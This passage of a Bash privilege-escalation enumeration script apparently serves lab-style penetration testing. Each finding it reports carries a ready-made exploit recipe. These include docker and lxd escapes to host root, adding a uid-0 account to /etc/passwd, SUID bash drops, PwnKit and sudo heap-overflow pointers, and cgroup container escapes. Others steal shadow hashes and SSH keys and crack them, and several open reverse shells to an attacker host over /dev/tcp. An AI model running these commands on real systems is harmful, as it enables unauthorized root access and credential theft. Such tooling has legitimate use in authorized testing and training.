    command -v sudo >/dev/null 2>&1 && sudover="$(sudo -V 2>/dev/null | grep -oiE 'Sudo version [0-9][0-9a-z.]+' | awk '{print $3}' | head -n1)"

    # --- KERNEL CVE CHECKS (delegated to comprehensive database) ---
    enum_kernel_cve_database
}

# ==============================================================================
# P1b: KERNEL HARDENING (sysctl)
# ==============================================================================
enum_kernel_hardening() {
    write_section "P1b: KERNEL HARDENING (sysctl)"
    check_budget || { write_growl "Budget exceeded — skipping kernel hardening"; return 0; }

    local val

    val="$(read_sysctl fs.protected_symlinks)"
    [ -z "$val" ] && track_gap "fs.protected_symlinks unreadable"
    [ "$val" = "0" ] && add_finding "P1b" "SYSCTL_PROTECTED_SYMLINKS" 65 "fs.protected_symlinks=0" \
        "Symlink attacks in world-writable dirs not restricted." \
        "# sysctl fs.protected_symlinks   (0 = vulnerable)\n# ln -s /etc/passwd /tmp/<predicted-name>"

    val="$(read_sysctl fs.protected_hardlinks)"
    [ -z "$val" ] && track_gap "fs.protected_hardlinks unreadable"
    [ "$val" = "0" ] && add_finding "P1b" "SYSCTL_PROTECTED_HARDLINKS" 60 "fs.protected_hardlinks=0" \
        "Hardlink attacks on files you do not own are possible." \
        "# sysctl fs.protected_hardlinks   (0 = vulnerable)"

    val="$(read_sysctl kernel.yama.ptrace_scope)"
    [ "$val" = "0" ] && add_finding "P1b" "SYSCTL_PTRACE_SCOPE" 55 "kernel.yama.ptrace_scope=0" \
        "Any process can ptrace same-UID processes." \
        "# gdb -p <pid>   (attach to same-UID target to dump memory)"

    val="$(read_sysctl kernel.kptr_restrict)"
    [ "$val" = "0" ] && add_finding "P1b" "SYSCTL_KPTR_RESTRICT" 40 "kernel.kptr_restrict=0" \
        "Kernel pointers exposed via /proc/kallsyms, defeating KASLR." \
        "# cat /proc/kallsyms"

    val="$(read_sysctl kernel.dmesg_restrict)"
    [ "$val" = "0" ] && add_finding "P1b" "SYSCTL_DMESG_RESTRICT" 35 "kernel.dmesg_restrict=0" \
        "Kernel ring buffer readable by unprivileged users." \
        "# dmesg | grep -iE 'addr|rip|segfault'"

    if [ -r /proc/self/status ]; then
        local nnp seccomp capeff
        nnp="$(awk '/^NoNewPrivs:/{print $2}' /proc/self/status 2>/dev/null)"
        seccomp="$(awk '/^Seccomp:/{print $2}' /proc/self/status 2>/dev/null)"
        capeff="$(awk '/^CapEff:/{print $2}' /proc/self/status 2>/dev/null)"
        write_track "Context: NoNewPrivs=${nnp:-?}  Seccomp=${seccomp:-?}  CapEff=${capeff:-?}"
    fi
}

# ==============================================================================
# P2: USER + GROUP ENUMERATION
# ==============================================================================
enum_users_groups() {
    write_section "P2: USER + GROUP ENUMERATION"
    check_budget || { write_growl "Budget exceeded — skipping P2"; return 0; }

    write_track "Current user: $_HPE_USER ($(id 2>/dev/null))"

    if [ -r /etc/passwd ]; then
        local uid0; uid0="$(awk -F: '($3==0){print $1}' /etc/passwd 2>/dev/null | tr '\n' ' ')"
        write_track "UID 0 accounts: $uid0"
        [ "$(printf '%s' "$uid0" | wc -w)" -gt 1 ] && \
            add_finding "P2" "UID0" 85 "Extra UID 0 accounts: $uid0" "Multiple UID 0 accounts." "# DETECTION: awk -F: '\$3==0' /etc/passwd\n# [TARGET] su $uid0\n# [TARGET] grep '$uid0' /etc/shadow   (if readable)\n#\n# METHOD A -- Switch to UID 0 account:\n#   [TARGET] su $uid0   (try empty password, common passwords)\n# METHOD B -- Crack hash:\n#   [KALI] hashcat -m 1800 hash.txt /usr/share/wordlists/rockyou.txt\n#\n# NEXT STEPS: whoami, id, cat /root/proof.txt"
        write_track "Shell users: $(grep -E '/(ba|z|k)?sh$' /etc/passwd 2>/dev/null | cut -d: -f1 | tr '\n' ' ')"
    fi

    local mygroups; mygroups="$(id -nG 2>/dev/null)"
    write_track "My groups: $mygroups"
    for g in sudo admin wheel docker lxd lxc incus disk video adm; do
        if printf ' %s ' "$mygroups" | grep -q " $g "; then
            case "$g" in
                docker)    add_finding "P2" "GROUP_DOCKER" 95 "Member of 'docker' group" "Root-equivalent: mount host /" \
                    "# DETECTION: id | grep docker\n#\n# METHOD A -- Mount host filesystem:\n#   [TARGET] docker run -v /:/host --rm -it alpine chroot /host sh\n#   # You are now root on the host filesystem\n#\n# METHOD B -- SUID bash drop:\n#   [TARGET] docker run -v /:/host --rm alpine sh -c 'cp /host/bin/bash /host/tmp/rootbash; chmod +s /host/tmp/rootbash'\n#   [TARGET] /tmp/rootbash -p\n#\n# METHOD C -- Reverse shell:\n#   [KALI] nc -lvnp <LPORT>\n#   [TARGET] docker run -v /:/host --rm alpine sh -c 'chroot /host bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'\n#\n# NEXT STEPS: whoami, cat /root/proof.txt" ;;
                lxd)       add_finding "P2" "GROUP_LXD" 95 "Member of 'lxd' group" "Root-equivalent: privileged container" "# === lxd/lxc group -> host root ===\n# 1) Need an image. If none present, import a tiny Alpine image:\n#      lxc image import ./alpine.tar.gz --alias alpine   # build on Kali (distrobuilder), or: lxc image copy images:alpine/3.18 local: --alias alpine\n# 2) lxc init alpine privesc -c security.privileged=true\n# 3) lxc config device add privesc hostroot disk source=/ path=/mnt/root recursive=true\n# 4) lxc start privesc\n# 5) lxc exec privesc /bin/sh\n# 6) inside container:  cd /mnt/root   -> full host filesystem, writable as root\n# VARIANT B (persistent): cp /mnt/root/bin/bash /mnt/root/tmp/rootbash; chmod +s /mnt/root/tmp/rootbash   (on host: /tmp/rootbash -p)\n# VARIANT A (reverse shell): lxc exec privesc -- /bin/sh -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'   (nc -lvnp <LPORT>)\n# (first use may need 'lxd init'; add '--project default' if lxc errors)" ;;
                disk)      add_finding "P2" "GROUP_DISK" 90 "Member of 'disk' group" "Raw block device access" \
                    "# DETECTION: id | grep disk\n#\n# METHOD A -- Read /etc/shadow via debugfs:\n#   [TARGET] rootdev=\$(df / | awk 'NR==2{print \$1}')\n#   [TARGET] debugfs \$rootdev -R 'cat /etc/shadow'\n#   [KALI] Save hashes, crack with hashcat -m 1800\n#\n# METHOD B -- Read SSH keys:\n#   [TARGET] debugfs \$rootdev -R 'cat /root/.ssh/id_rsa'\n#   [KALI] chmod 600 id_rsa && ssh -i id_rsa root@<TARGET>\n#\n# NEXT STEPS: su <user> with cracked password" ;;
                adm)       add_finding "P2" "GROUP_ADM" 55 "Member of 'adm' group" "Can read system logs" "# DETECTION: id | grep adm\n# [TARGET] grep -riE 'password|passwd|pass=' /var/log/ 2>/dev/null\n# [TARGET] grep -riE 'authentication failure|Failed password' /var/log/auth.log\n# [TARGET] grep -riE 'mysql.*-p|ssh.*@' /var/log/syslog\n#\n# METHOD A -- Extract credentials from logs:\n#   [TARGET] Search log files for cleartext passwords\n#   [TARGET] Try found credentials: su <user> / ssh <user>@localhost\n#\n# NEXT STEPS: check /var/log/auth.log, syslog, apache2/*.log" ;;
                video)     add_finding "P2" "GROUP_VIDEO" 50 "Member of 'video' group" "Can read framebuffer" "# DETECTION: id | grep video\n# [TARGET] cat /dev/fb0 > /tmp/screen.raw\n# [TARGET] cat /sys/class/graphics/fb0/virtual_size   (get resolution WxH)\n#\n# METHOD A -- Capture screen (if someone is logged in at console):\n#   [TARGET] cat /dev/fb0 > /tmp/screen.raw\n#   [KALI] scp user@<TARGET>:/tmp/screen.raw .\n#   [KALI] ffmpeg -f rawvideo -pix_fmt bgra -s WxH -i screen.raw screen.png\n#\n# NEXT STEPS: look for credentials in captured screen output" ;;
                sudo|admin|wheel) add_finding "P2" "GROUP_SUDO" 80 "Member of admin group '$g'" "Likely broad sudo rights" "# DETECTION: id | grep -E 'sudo|admin|wheel'\n# [TARGET] sudo -n -l   (check without password)\n#\n# METHOD A -- If NOPASSWD:\n#   [TARGET] sudo su -\n#   [TARGET] sudo /bin/bash\n#\n# METHOD B -- If password needed:\n#   [TARGET] sudo -l   (enter known password)\n#   [TARGET] sudo su -\n#\n# NEXT STEPS: whoami, cat /root/proof.txt" ;;
            esac
        fi
    done

    [ -r /etc/shadow ] && { write_bite "/etc/shadow is READABLE"; add_finding "P2" "SHADOW_READABLE" 98 "/etc/shadow is readable" "Password hashes exposed." "# =========================================================\n# === METHOD A -- Crack hashes offline ===\n# =========================================================\n# [TARGET] cat /etc/shadow > /tmp/shadow.txt\n# [TARGET] cat /etc/passwd > /tmp/passwd.txt\n# [KALI]   scp user@target:/tmp/*.txt .\n# [KALI]   unshadow passwd.txt shadow.txt > combined.txt\n# [KALI]   hashcat -m 1800 combined.txt /usr/share/wordlists/rockyou.txt\n# [KALI]   john combined.txt --wordlist=/usr/share/wordlists/rockyou.txt\n# =========================================================\n# === METHOD B -- Spray with nxc ===\n# =========================================================\n# [KALI]   nxc ssh target -u users.txt -p cracked_passwords.txt\n# =========================================================\n# NEXT STEPS: su <user> with cracked password, then sudo -l"; }
    [ -w /etc/passwd ] && { write_bite "/etc/passwd is WRITABLE"; add_finding "P2" "PASSWD_WRITABLE" 99 "/etc/passwd is writable" "Append uid=0 account." "# =========================================================\n# === METHOD A -- Add uid-0 account (FASTEST) ===\n# =========================================================\n# [TARGET] openssl passwd -1 password\n# [TARGET] echo 'hacker:<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd\n# [TARGET] su hacker   (password: password)\n# =========================================================\n# === METHOD B -- SUID bash ===\n# =========================================================\n# [TARGET] cp /bin/bash /tmp/rootbash\n# [TARGET] chmod +s /tmp/rootbash\n# [TARGET] /tmp/rootbash -p\n# =========================================================\n# NEXT STEPS: whoami, cat /root/proof.txt"; }
    [ -r /etc/sudoers ] && add_finding "P2" "SUDOERS_READABLE" 78 "/etc/sudoers readable" "Inspect for NOPASSWD rules." "# DETECTION: ls -la /etc/sudoers\n# [TARGET] cat /etc/sudoers\n# [TARGET] grep -iE 'NOPASSWD|ALL=|!root' /etc/sudoers\n#\n# METHOD A -- Identify exploitable rules:\n#   [TARGET] Look for: user ALL=(ALL) NOPASSWD: /path/to/binary\n#   [TARGET] Check GTFOBins for each allowed binary\n#   [TARGET] If ALL=(ALL) NOPASSWD: ALL -> sudo su -\n#\n# NEXT STEPS: sudo -n -l (run as current user to see your rules)"

    local hist hits
    for hist in "$HOME/.bash_history" "$HOME/.zsh_history" /home/*/.bash_history /root/.bash_history; do
        [ -r "$hist" ] || continue
        hits="$(grep -iE 'pass(word|wd)?=|mysql +-u|ssh +[a-z].*@|sshpass|--password' "$hist" 2>/dev/null | head -n 5)"
        [ -n "$hits" ] && add_finding "P2" "HISTORY_CREDS" 72 "Credential hints in $hist" "Password/login patterns in history." \
            "# DETECTION: grep -iE 'pass|mysql.*-p|ssh|sshpass|curl.*-u' $hist\n#\n# METHOD A -- Extract and reuse credentials:\n#   [TARGET] grep -iE 'pass|mysql.*-p|ssh|sshpass' $hist\n#   [TARGET] Look for: mysql -u user -p'password', sshpass -p 'pass', curl -u user:pass\n#   [TARGET] su <user>   (try found password)\n#   [KALI] ssh <user>@<TARGET>   (try found password)\n#   [KALI] nxc ssh <TARGET> -u <user> -p <password>\n#\n# NEXT STEPS: check for password reuse across accounts, sudo -l"
    done

    local sshd keyf
    for sshd in "$HOME/.ssh" /home/*/.ssh /root/.ssh; do
        [ -d "$sshd" ] || continue
        for keyf in "$sshd"/id_rsa "$sshd"/id_ecdsa "$sshd"/id_ed25519; do
            [ -r "$keyf" ] && add_finding "P2" "SSHKEY" 88 "Readable SSH private key: $keyf" "Reuse to log in." "# DETECTION: find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' 2>/dev/null\n# [TARGET] cat $keyf   (copy the key)\n# [TARGET] head -1 $keyf   (check: ENCRYPTED or not)\n#\n# METHOD A -- Use key directly (no passphrase):\n#   [KALI] Save key to id_rsa_stolen\n#   [KALI] chmod 600 id_rsa_stolen\n#   [KALI] ssh -i id_rsa_stolen <user>@<TARGET>\n#\n# METHOD B -- Crack passphrase (if ENCRYPTED):\n#   [KALI] ssh2john id_rsa_stolen > hash.txt\n#   [KALI] john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt\n#   [KALI] ssh -i id_rsa_stolen <user>@<TARGET>\n#\n# NEXT STEPS: sudo -l, check authorized_keys for other users"
        done
    done
}

# ==============================================================================
# P2b: /etc/gshadow
# ==============================================================================
check_gshadow() {
    check_budget || return 0
    local gsh="/etc/gshadow"
    [ -e "$gsh" ] || return 0
    if [ -w "$gsh" ]; then
        add_finding "P2" "GSHADOW_WRITABLE" 92 "$gsh is writable" \
            "Group password hashes and admin membership can be altered." \
            "# Edit gshadow to join sudo/docker/disk group"
    elif [ -r "$gsh" ]; then
        add_finding "P2" "GSHADOW_READABLE" 85 "$gsh is readable" \
            "Group password hashes exposed, crackable offline." \
            "# crack group hashes, then: newgrp <group>"
    fi
}

# ==============================================================================
# P3: SUDO + SUID + SGID + CAPABILITIES 
# ==============================================================================
enum_sudo_suid_caps() {
    write_section "P3: SUDO + SUID + SGID + CAPABILITIES"
    local gtfo g_cmd g_class

    # --- 3A: SUDO ---
    check_budget || return 0
    local sudo_out; sudo_out="$(sudo -n -l 2>/dev/null)"
    # sudo -l without -n removed — blocks on password prompt
    if [ -z "$sudo_out" ]; then
        write_track "P3: sudo -n -l returned nothing (no cached creds)"
        add_finding "P3_SUDO" "SUDO_NEEDS_PASSWORD" "MEDIUM" 65 \
            "sudo requires password (cached creds not available)" \
            "sudo -n -l returned nothing. The user may still have sudo rights that require a password.\nDETECTION: sudo -n -l (returned empty)" \
            "# =========================================================\n# WHEN YOU GET A PASSWORD, CHECK SUDO:\n# =========================================================\n# [TARGET] echo 'PASSWORD' | sudo -S -l\n# [TARGET] su - <user>; sudo -l\n#\n# If sudo (ALL:ALL) ALL with password:\n# [TARGET] echo 'PASSWORD' | sudo -S su -\n# [TARGET] echo 'PASSWORD' | sudo -S /bin/bash\n#\n# Common password sources to try:\n# [TARGET] cat /etc/shadow   (if readable, crack with hashcat)\n# [TARGET] grep -r password /var/www/ /opt/ /home/ 2>/dev/null\n# [TARGET] cat ~/.bash_history | grep -i pass\n# [TARGET] cat /var/mail/*\n#\n# NEXT STEPS:\n#   Once you have sudo access: sudo su -\n#   cat /root/proof.txt"
    fi

    if [ -n "$sudo_out" ]; then
        printf '%s\n' "$sudo_out" | grep -Eqi 'env_keep.*LD_PRELOAD' && \
            add_finding "P3_SUDO" "SUDO_ENV_LDPRELOAD" "CRITICAL" 95 "sudo env_keep+=LD_PRELOAD" \
                "Compile malicious .so, sudo LD_PRELOAD=x.so <binary>" \
                "# gcc -fPIC -shared -nostartfiles -o /tmp/x.so evil.c\n# sudo LD_PRELOAD=/tmp/x.so <allowed-binary>"

        printf '%s\n' "$sudo_out" | grep -Eqi 'env_keep.*LD_LIBRARY_PATH' && \
            add_finding "P3_SUDO" "SUDO_ENV_LD_LIBRARY_PATH" "CRITICAL" 94 "sudo env_keep+=LD_LIBRARY_PATH" \
                "Hijack a lib the allowed binary loads" \
                "# ldd /path/to/binary\n# sudo LD_LIBRARY_PATH=/tmp <allowed-binary>"

        printf '%s\n' "$sudo_out" | grep -Eq '\(ALL.*\).*NOPASSWD.*ALL' && \
            add_finding "P3_SUDO" "SUDO_ALL_NOPASSWD" "CRITICAL" 99 "sudo (ALL) NOPASSWD: ALL" \
                "Full passwordless root" "# sudo su - ; or sudo bash -p"

        local line cmdpart tok binbase binnorm nopasswd
        while IFS= read -r line; do
            printf '%s\n' "$line" | grep -Eq '\).*/' || continue
            nopasswd=0; printf '%s\n' "$line" | grep -q 'NOPASSWD' && nopasswd=1
            cmdpart="${line##*\)}"
            cmdpart="$(printf '%s\n' "$cmdpart" | sed -E 's/^[[:space:]]*(NOPASSWD:|PASSWD:|SETENV:|NOEXEC:)?[[:space:]]*//g')"
            local IFS_OLD="$IFS"; IFS=','
            for tok in $cmdpart; do
                IFS="$IFS_OLD"
                tok="$(printf '%s\n' "$tok" | sed -E 's/^[[:space:]]+//; s/[[:space:]].*$//')"
                [ -z "$tok" ] && continue
                case "$tok" in /*) binbase="$(_hpe_basename "$tok")" ;; ALL) continue ;; *) binbase="$tok" ;; esac
                [ -z "$binbase" ] && continue
                gtfo="$(gtfobins_lookup "$binbase" sudo 2>/dev/null | head -1)"
                if [ -z "$gtfo" ]; then
                    binnorm="$(_hpe_strip_version "$binbase")"
                    [ "$binnorm" != "$binbase" ] && gtfo="$(gtfobins_lookup "$binnorm" sudo 2>/dev/null | head -1)"
                fi
                if [ -n "$gtfo" ]; then
                    g_cmd="$(_hpe_gtfo_cmd "$gtfo")"
                    g_class="$(_hpe_gtfo_class "$gtfo")"
                    if [ "$nopasswd" -eq 1 ]; then
                        add_finding "P3_SUDO" "SUDO_NOPASSWD_GTFO" "CRITICAL" 97 "sudo $binbase (NOPASSWD, $g_class)" \
                            "GTFOBins match — runs as root without password" \
                            "# DETECTION: sudo -n -l | grep $binbase\n# GTFOBins $g_class exploit:\n#\n# METHOD A -- GTFOBins (NOPASSWD):\n#   [TARGET] $g_cmd\n#\n# METHOD B -- SUID bash drop:\n#   [TARGET] sudo $binbase   # then from shell: cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n#   [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS: whoami, cat /root/proof.txt"
                    else
                        add_finding "P3_SUDO" "SUDO_GTFO" "HIGH" 89 "sudo $binbase (password required, $g_class)" \
                            "GTFOBins match — needs user's password" \
                            "# DETECTION: sudo -n -l | grep $binbase\n# GTFOBins $g_class exploit:\n#\n# METHOD A -- GTFOBins (password required):\n#   [TARGET] sudo $g_cmd   (enter user's password when prompted)\n#\n# METHOD B -- SUID bash drop:\n#   [TARGET] sudo $binbase   # then: cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n#   [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS: whoami, cat /root/proof.txt"
                    fi
                fi
                IFS=','
            done; IFS="$IFS_OLD"
        done <<< "$sudo_out"

        local sudo_ver_num
        sudo_ver_num="$(sudo -V 2>/dev/null | grep -Eo '[0-9]+\.[0-9]+(\.[0-9]+)?(p[0-9]+)?' | head -1)"
        if [ -n "$sudo_ver_num" ]; then
            local base="${sudo_ver_num%p*}" maj min patch vuln=0
            maj="$(printf '%s' "$base" | cut -d. -f1)"; min="$(printf '%s' "$base" | cut -d. -f2)"
            patch="$(printf '%s' "$base" | cut -d. -f3)"; [ -z "$patch" ] && patch=0
            [ "$maj" = "1" ] && [ "$min" = "8" ] && [ "$patch" -ge 2 ] && [ "$patch" -le 31 ] && vuln=1
            [ "$maj" = "1" ] && [ "$min" = "9" ] && [ "$patch" -le 5 ] && vuln=1
            [ "$vuln" -eq 1 ] && add_finding "P3_SUDO" "SUDO_CVE_2021_3156" "CRITICAL" 95 \
                "sudo $sudo_ver_num (Baron Samedit CVE-2021-3156)" "Heap overflow in sudoedit -s" \
                "# sudoedit -s '\\' \$(python3 -c 'print(\"A\"*1000)')\n# github.com/blasty/CVE-2021-3156"
        fi
    fi

    # --- 3B: SUID binaries (hardened: -xdev, symlink check, stat verify) ---
    check_budget || return 0
    local std_suid=" su sudo passwd ping ping6 mount umount chfn chsh newgrp gpasswd pkexec "
    std_suid+="fusermount fusermount3 ntfs-3g dbus-daemon-launch-helper "
    std_suid+="polkit-agent-helper-1 ssh-keysign chrome-sandbox vmware-authtrampoline "
    std_suid+="at crontab sg expiry unix_chkpwd pam_timestamp_check "
    std_suid+="mount.nfs mount.cifs mount.ecryptfs_private umount.ecryptfs_private "
    std_suid+="snap-confine snap-update-ns write wall locate mlocate Xorg Xorg.wrap "

    local f fbase fnorm
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        [[ -L "$f" ]] && continue
        [ -e "$f" ] || continue
        _hpe_is_suid "$f" || continue
        fbase="$(_hpe_basename "$f")"
        gtfo="$(gtfobins_lookup "$fbase" suid 2>/dev/null | head -1)"
        if [ -z "$gtfo" ]; then
            fnorm="$(_hpe_strip_version "$fbase")"
            [ "$fnorm" != "$fbase" ] && gtfo="$(gtfobins_lookup "$fnorm" suid 2>/dev/null | head -1)"
        fi
        if [ -n "$gtfo" ]; then
            g_cmd="$(_hpe_gtfo_cmd "$gtfo")"; g_class="$(_hpe_gtfo_class "$gtfo")"
            local _suid_exploit="# DETECTION: find / -perm -4000 -type f 2>/dev/null | grep $fbase\n# [TARGET] ls -la $f\n#\n# METHOD A -- GTFOBins SUID $g_class:\n#   [TARGET] $g_cmd\n#\n# METHOD B -- SUID bash drop (if shell obtained):\n#   [TARGET] cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n#   [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS: whoami, cat /root/proof.txt"
            case "$g_class" in
                shell) add_finding "P3_SUID" "SUID_GTFO" "CRITICAL" 96 "SUID $f (root shell)" "GTFOBins SUID shell" "$_suid_exploit" ;;
                write) add_finding "P3_SUID" "SUID_GTFO" "CRITICAL" 95 "SUID $f (file write)" "GTFOBins SUID write" "$_suid_exploit" ;;
                read)  add_finding "P3_SUID" "SUID_GTFO" "HIGH" 85 "SUID $f (file read)" "GTFOBins SUID read" "$_suid_exploit" ;;
                exfil) add_finding "P3_SUID" "SUID_GTFO" "HIGH" 82 "SUID $f (exfiltration)" "GTFOBins SUID exfil" "$_suid_exploit" ;;
                *)     add_finding "P3_SUID" "SUID_GTFO" "CRITICAL" 96 "SUID $f" "GTFOBins SUID match" "$_suid_exploit" ;;
            esac
        elif [ "$fbase" = "pkexec" ]; then
            add_finding "P3_SUID" "SUID_PKEXEC_PWNKIT" "CRITICAL" 94 "SUID pkexec (PwnKit CVE-2021-4034)" \
                "SUID pkexec -> PwnKit" "# === PwnKit CVE-2021-4034 (SUID pkexec, polkit < 0.120) -> root ===\n# Compile-and-run (berdav PoC):\n#   git clone https://github.com/berdav/CVE-2021-4034 && cd CVE-2021-4034 && make\n#   ./cve-2021-4034            # pops a root shell (#)\n# VARIANT B (persistent): from that root shell:  cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash   (later: /tmp/rootbash -p)\n# VARIANT A (reverse shell): from the root shell:  bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1   (nc -lvnp <LPORT>)\n# Offline build if no git:  searchsploit -m linux/local/50689.c ; gcc 50689.c -o pwnkit ; ./pwnkit\n# Confirm applicability:  pkexec --version   (patched 2022-01-25)"
        elif ! printf '%s' "$std_suid" | grep -q " $fbase "; then
            add_finding "P3_SUID" "SUID_NONSTANDARD" "MEDIUM" 72 "SUID $f (non-standard)" \
                "Not in baseline. Inspect manually." "# DETECTION: find / -perm -4000 -type f 2>/dev/null\n# VERIFICATION -- identify what this binary really is:\n# [TARGET] file '$f'                    (file type)\n# [TARGET] '$f' --help 2>&1 | head -5    (help output reveals identity)\n# [TARGET] '$f' --version 2>&1 | head -3  (version string)\n# [TARGET] ls -la '$f'                   (permissions + owner)\n# [TARGET] ltrace '$f' 2>&1 | head -20   (library calls)\n# [TARGET] strace '$f' 2>&1 | head -20   (system calls)\n#\n# METHOD A -- If binary IS a known tool (renamed find/bash/python/etc):\n# [TARGET] Use the original tool's GTFOBins technique\n# [TARGET] Example for find: '$f' . -exec /bin/sh -p \\; -quit\n# [TARGET] Example for bash: '$f' -p\n# [TARGET] Example for python: '$f' -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'\n#\n# METHOD B -- If binary calls system() or runs commands:\n# [TARGET] strings '$f' | grep -iE 'system|exec|popen|/bin|/usr'\n# [TARGET] If it calls a command without full path -> PATH hijack:\n#   [TARGET] export PATH=/tmp:$PATH\n#   [TARGET] echo '#!/bin/bash' > /tmp/<called_command>\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /tmp/<called_command>\n#   [TARGET] chmod +x /tmp/<called_command>\n#   [TARGET] '$f'\n#   [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS:\n#   whoami (confirm root)\n#   cat /root/proof.txt"
        fi
    done < <(_hpe_timeout 60 find / -xdev -type f ! -type l -perm -4000 2>/dev/null)

    # --- 3C: SGID binaries ---
    check_budget || return 0
    while IFS= read -r f; do
        [ -z "$f" ] && continue; [[ -L "$f" ]] && continue; [ -e "$f" ] || continue
        _hpe_is_sgid "$f" || continue
        fbase="$(_hpe_basename "$f")"
        gtfo="$(gtfobins_lookup "$fbase" suid 2>/dev/null | head -1)"
        [ -z "$gtfo" ] && { fnorm="$(_hpe_strip_version "$fbase")"; [ "$fnorm" != "$fbase" ] && gtfo="$(gtfobins_lookup "$fnorm" suid 2>/dev/null | head -1)"; }
        [ -z "$gtfo" ] && continue
        g_cmd="$(_hpe_gtfo_cmd "$gtfo")"; g_class="$(_hpe_gtfo_class "$gtfo")"
        add_finding "P3_SGID" "SGID_GTFO" "HIGH" 86 "SGID $f ($g_class)" "GTFOBins SGID match" \
            "# DETECTION: find / -perm -2000 -type f 2>/dev/null | grep $fbase\n# [TARGET] ls -la $f\n#\n# METHOD A -- GTFOBins SGID $g_class:\n#   [TARGET] $g_cmd\n#\n# NEXT STEPS: check what group owns the binary, what files that group can access"
    done < <(_hpe_timeout 60 find / -xdev -type f ! -type l -perm -2000 2>/dev/null)

    # --- 3D: File capabilities ---
    check_budget || return 0
    if command -v getcap >/dev/null 2>&1; then
        local capline capfile caps capbase capnorm
        while IFS= read -r capline; do
            [ -z "$capline" ] && continue
            capfile="$(printf '%s' "$capline" | awk '{print $1}')"
            caps="$(printf '%s' "$capline" | sed -E 's/^[^ ]+[[:space:]]+//')"
            capbase="$(_hpe_basename "$capfile")"
            capnorm="$(_hpe_strip_version "$capbase")"
            case "$caps" in
                *cap_setuid*)
                    local cap_cmd=""
                    case "$capnorm" in
                        python3|python) cap_cmd="$capfile -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'" ;;
                        perl)           cap_cmd="$capfile -e 'use POSIX; POSIX::setuid(0); exec \"/bin/sh\";'" ;;
                        ruby)           cap_cmd="$capfile -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'" ;;
                        node*)          cap_cmd="$capfile -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/sh\",[\"-p\"],{stdio:\"inherit\"})'" ;;
                        php)            cap_cmd="$capfile -r 'posix_setuid(0); system(\"/bin/sh\");'" ;;
                    esac
                    add_finding "P3_CAPS" "CAP_SETUID" "CRITICAL" 96 "$capfile = $caps" "cap_setuid -> instant root" \
                        "# DETECTION: getcap -r / 2>/dev/null | grep cap_setuid\n#\n# METHOD A -- setuid(0) to root:\n#   [TARGET] $cap_cmd\n#\n# METHOD B -- SUID bash drop:\n#   [TARGET] From the root shell: cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n#   [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS: whoami, cat /root/proof.txt" ;;
                *cap_sys_admin*) add_finding "P3_CAPS" "CAP_SYS_ADMIN" "CRITICAL" 93 "$capfile = $caps" "Near-root: mount, namespaces" "# === CAP_SYS_ADMIN (mount + namespaces) -> root ===\n# This cap permits mount(2). If the binary runs commands (or spawns a shell), use one of:\n# ROUTE 1 - bind-mount a crafted /etc/passwd (persistent root account):\n#   cp /etc/passwd /tmp/passwd\n#   echo \"r00t:\$(openssl passwd -1 pass123):0:0::/root:/bin/bash\" >> /tmp/passwd\n#   mount --bind /tmp/passwd /etc/passwd    # needs cap_sys_admin ; then:  su r00t   (pass123)\n# ROUTE 2 - cgroup-v1 release_agent escape (when run inside a container):\n#   mkdir /tmp/c; mount -t cgroup -o memory cgroup /tmp/c; mkdir /tmp/c/x; echo 1 > /tmp/c/x/notify_on_release\n#   echo /cmd > /tmp/c/release_agent\n#   echo '#!/bin/sh' > /cmd; echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /cmd; chmod +x /cmd\n#   sh -c 'echo \$\$ > /tmp/c/x/cgroup.procs'    # fires /cmd as root -> /tmp/rootbash -p\n# VARIANT A (reverse shell): put  bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1  inside /cmd (nc -lvnp <LPORT>)" ;;
                *cap_dac_override*) add_finding "P3_CAPS" "CAP_DAC_OVERRIDE" "CRITICAL" 92 "$capfile = $caps" "Bypass ALL file read/write permissions" "# === CAP_DAC_OVERRIDE (bypass file write perms) -> root ===\n# The binary can write ANY file regardless of permissions -> add a uid-0 account.\n# VARIANT B (persistent root account) - shell/writer binary that holds the cap:\n#   echo \"r00t:\$(openssl passwd -1 pass123):0:0::/root:/bin/bash\" >> /etc/passwd\n#   python3 example:  python3 -c 'open(\"/etc/passwd\",\"a\").write(\"r00t:x:0:0::/root:/bin/bash\\\\n\")'  (then give it a password/hash)\n#   then:  su r00t     (password: pass123)\n# Alt: blank root in /etc/shadow (set the 2nd field empty) then:  su root\n# VARIANT A (reverse shell): after  su r00t , run  bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1   (nc -lvnp <LPORT>)" ;;
                *cap_dac_read_search*) add_finding "P3_CAPS" "CAP_DAC_READ" "HIGH" 85 "$capfile = $caps" "Bypass file READ permissions" \
                    "# DETECTION: getcap -r / 2>/dev/null | grep cap_dac_read_search\n#\n# METHOD A -- Read /etc/shadow:\n#   [TARGET] $capfile /etc/shadow > /tmp/shadow.txt\n#   [KALI] hashcat -m 1800 shadow.txt /usr/share/wordlists/rockyou.txt\n#\n# METHOD B -- Read SSH keys:\n#   [TARGET] $capfile /root/.ssh/id_rsa\n#   [KALI] chmod 600 id_rsa && ssh -i id_rsa root@<TARGET>\n#\n# NEXT STEPS: su <user> with cracked password" ;;
